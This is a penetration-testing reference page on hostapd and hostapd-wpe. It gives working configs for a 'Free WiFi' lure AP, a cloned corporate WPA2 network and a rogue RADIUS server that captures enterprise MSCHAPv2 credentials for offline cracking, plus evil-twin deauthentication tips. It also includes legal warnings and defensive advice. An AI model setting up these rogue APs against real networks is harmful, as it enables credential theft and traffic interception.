# Hostapd

**hostapd** is a user-space daemon that turns a Linux wireless card into a fully configurable access point, making it the workhorse behind rogue APs, evil-twin attacks, and enterprise (802.1X) credential-capture setups.

## Overview

hostapd (Host Access Point Daemon) implements AP-side IEEE 802.11 management, WPA/WPA2/WPA3 authentication, and an optional integrated RADIUS/EAP authenticator. Because every parameter — SSID, channel, encryption, beacon behaviour — is defined in a plain text config file, hostapd gives far more control than a quick `airbase-ng` launch and is the standard choice when the fake AP must look and behave like a real one.

Two variants matter in wireless testing:

- **hostapd** — the upstream daemon, used to build open or WPA2-PSK rogue APs that clients will happily associate with.
- **hostapd-wpe** (Wireless Pwnage Edition) — a patched build that acts as a rogue RADIUS server, accepting any EAP handshake and logging the username plus the MSCHAPv2 challenge/response so the credentials can be cracked offline. It is the core of WPA2-Enterprise evil-twin attacks.

## Installation

```bash
sudo apt update
sudo apt install hostapd
```

Install the enterprise credential-capture variant separately:

```bash
sudo apt install hostapd-wpe
```

Verify the binaries are present:

```bash
hostapd -v
which hostapd hostapd-wpe
```

> On many distros the packaged `hostapd` service is masked by default. Stop and unmask NetworkManager control of the interface before launching a manual AP, otherwise the two will fight over the card.

## Syntax

```bash
hostapd [options] <config-file>
```

```bash
hostapd-wpe [options] <config-file>
```

> The daemon runs in the foreground and prints association events to the terminal. Add `-B` to daemonize, or `-dd` for verbose debug output while troubleshooting.

## Parameters

These are the core directives you place inside `hostapd.conf`, not command-line flags.

| Directive | Description | Example |
|---|---|---|
| `interface=` | Wireless interface hostapd controls (managed mode, not monitor) | `interface=wlan0` |
| `driver=` | Driver backend; `nl80211` covers modern mac80211 cards | `driver=nl80211` |
| `ssid=` | Network name broadcast in beacons | `ssid=CorpWiFi` |
| `channel=` | Operating channel (must match `hw_mode`) | `channel=6` |
| `hw_mode=` | PHY band: `g` (2.4 GHz), `a` (5 GHz), `b` (legacy) | `hw_mode=g` |
| `wpa=` | Security mode: omit for open, `2` for WPA2, `3`/mixed for WPA3 | `wpa=2` |
| `wpa_passphrase=` | Pre-shared key (8–63 chars) for WPA2-PSK | `wpa_passphrase=Password123` |
| `wpa_key_mgmt=` | Auth suite: `WPA-PSK` or `WPA-EAP` (enterprise) | `wpa_key_mgmt=WPA-PSK` |
| `rsn_pairwise=` | Cipher for WPA2/RSN | `rsn_pairwise=CCMP` |
| `auth_algs=` | Open (`1`) / shared (`2`) / both (`3`) authentication | `auth_algs=1` |
| `ignore_broadcast_ssid=` | `0` broadcast, `1` hide the SSID | `ignore_broadcast_ssid=0` |

The command-line flags are minimal:

| Flag | Description |
|---|---|
| `-B` | Run in the background (daemon) |
| `-d` / `-dd` | Debug / verbose debug logging |
| `-P <file>` | Write the PID to a file |
| `-t` | Prefix log lines with timestamps |

## Examples

### Open rogue AP

A no-encryption AP that any client can join — the classic "Free WiFi" lure. Save as `open.conf`:

```conf
interface=wlan0
driver=nl80211
ssid=Free_Airport_WiFi
hw_mode=g
channel=6
auth_algs=1
ignore_broadcast_ssid=0
```

Launch it:

```bash
sudo hostapd open.conf
```

### WPA2-PSK access point

An encrypted AP that mirrors a real WPA2 network. Save as `wpa2.conf`:

```conf
interface=wlan0
driver=nl80211
ssid=CorpWiFi
hw_mode=g
channel=6
auth_algs=1
ignore_broadcast_ssid=0

wpa=2
wpa_passphrase=Password123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
```

```bash
sudo hostapd wpa2.conf
```

### Enterprise credential capture (hostapd-wpe)

For WPA2-Enterprise targets, `hostapd-wpe` presents a rogue RADIUS server and records the EAP identity and MSCHAPv2 exchange. Save as `wpe.conf`:

```conf
interface=wlan0
driver=nl80211
ssid=CorpWiFi
hw_mode=g
channel=6
auth_algs=1

wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
rsn_pairwise=CCMP

ieee8021x=1
eap_server=1
eap_user_file=hostapd-wpe.eap_user
ca_cert=hostapd-wpe.ca.pem
server_cert=hostapd-wpe.server.pem
private_key=hostapd-wpe.server.pem
private_key_passwd=whatever
```

```bash
sudo hostapd-wpe wpe.conf
```

When a client attempts to authenticate, hostapd-wpe prints the captured username and challenge/response, and also writes them to `hostapd-wpe.log`:

```bash
username:   jsmith
challenge:  8a:4f:...:c1
response:   6d:2e:...:9b
```

Feed the captured hash into `asleap` or `hashcat` (mode `5500`) to recover the plaintext password offline.

## Practical Usage

hostapd only manages the radio and authentication layer. To build a working rogue AP that clients can route through, pair it with an IP stack:

1. Assign the AP interface an address and bring it up:

```bash
sudo ip addr add 10.0.0.1/24 dev wlan0
sudo ip link set wlan0 up
```

2. Serve DHCP and DNS with `dnsmasq` bound to the same interface (see [dnsmasq](dnsmasq.md)).

3. Enable forwarding and NAT toward the upstream (internet-facing) interface:

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

4. Start hostapd last, after the interface is configured, so clients receive a lease the moment they associate.

For evil-twin scenarios, combine hostapd with a deauthentication attack against the real AP to push clients onto your identical SSID.

## Tips

- Run `sudo airmon-ng check kill` (or stop NetworkManager) before starting hostapd — a network manager reclaiming the card is the most common cause of instant failure.
- hostapd needs the interface in **managed/AP mode**, not monitor mode. Do not run `airmon-ng start` on it first, unlike `airbase-ng`.
- Match the `channel` to the legitimate AP so the twin looks authentic and clients roam cleanly.
- Use `-dd` during setup to watch the full association and 4-way handshake; drop it for a clean run.
- For enterprise attacks, an SSID that matches a network the target device already trusts will trigger automatic EAP authentication with no user interaction.

## Security Considerations

- Standing up an AP that impersonates a network you do not own, capturing traffic, or harvesting enterprise credentials is illegal without **explicit written authorization**. Keep testing to lab environments or a signed engagement scope.
- Captured MSCHAPv2 material is sensitive credential data — store it encrypted and destroy it per your rules of engagement once the assessment is complete.
- Defensively, WPA2-Enterprise clients must be configured to **validate the RADIUS server certificate** and pin the CA; without that check, hostapd-wpe attacks succeed silently. Recommend certificate validation and 802.1X server-cert pinning in findings.
- WPA3-SAE and Protected Management Frames (PMF) blunt many rogue-AP and deauth workflows; flag legacy WPA2-only deployments as a risk.

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `Could not configure driver mode` | Interface still managed by NetworkManager | `sudo airmon-ng check kill` then retry |
| `nl80211: Could not set channel` | Card lacks AP-mode support on that band | Choose a valid channel or use an AP-capable adapter (e.g. Atheros) |
| Clients see the SSID but cannot associate | Interface has no IP / no DHCP | Assign an address and start `dnsmasq` |
| hostapd exits immediately | Syntax error in config | Run with `-dd` and read the first error line |
| WPA2 clients rejected | Passphrase not 8–63 characters | Correct `wpa_passphrase=` length |
| No EAP creds logged (wpe) | Client validated the server cert | Expected on a hardened client; note it as a positive control |

## References

- hostapd documentation — https://w1.fi/hostapd/
- hostapd-wpe (Wireless Pwnage Edition) — https://github.com/OpenSecurityResearch/hostapd-wpe
- Kali Tools: hostapd — https://www.kali.org/tools/hostapd/

## Related

- [Wireless MITM & Rogue Access Points](Readme.md) — module index
- [Airbase-ng](Airbase-ng.md) — lightweight alternative for quick rogue APs
- [Fake-Access-Point(Evil-Twin-Attack)](Fake-Access-Point(Evil-Twin-Attack).md) — the attack hostapd builds
- [dnsmasq](dnsmasq.md) — DHCP and DNS behind the rogue AP
- [Wifiphisher](Wifiphisher.md) — automated evil-twin phishing built on similar primitives
- [Wifipumpkin3](Wifipumpkin3.md) — rogue AP attack framework
- [WiFi-Pineapple](WiFi-Pineapple.md) — hardware evil-twin platform
- [Wireless-Authentication](../Wireless-Encryption-and-Authentication/Wireless-Authentication.md) — WPA2-PSK and WPA2-Enterprise auth internals
- [Real-Life-Wi-Fi-Penetration-Testing-Scenario](../Enterprise-Wireless-Security-and-Reporting/Real-Life-Wi-Fi-Penetration-Testing-Scenario.md) — end-to-end engagement walkthrough
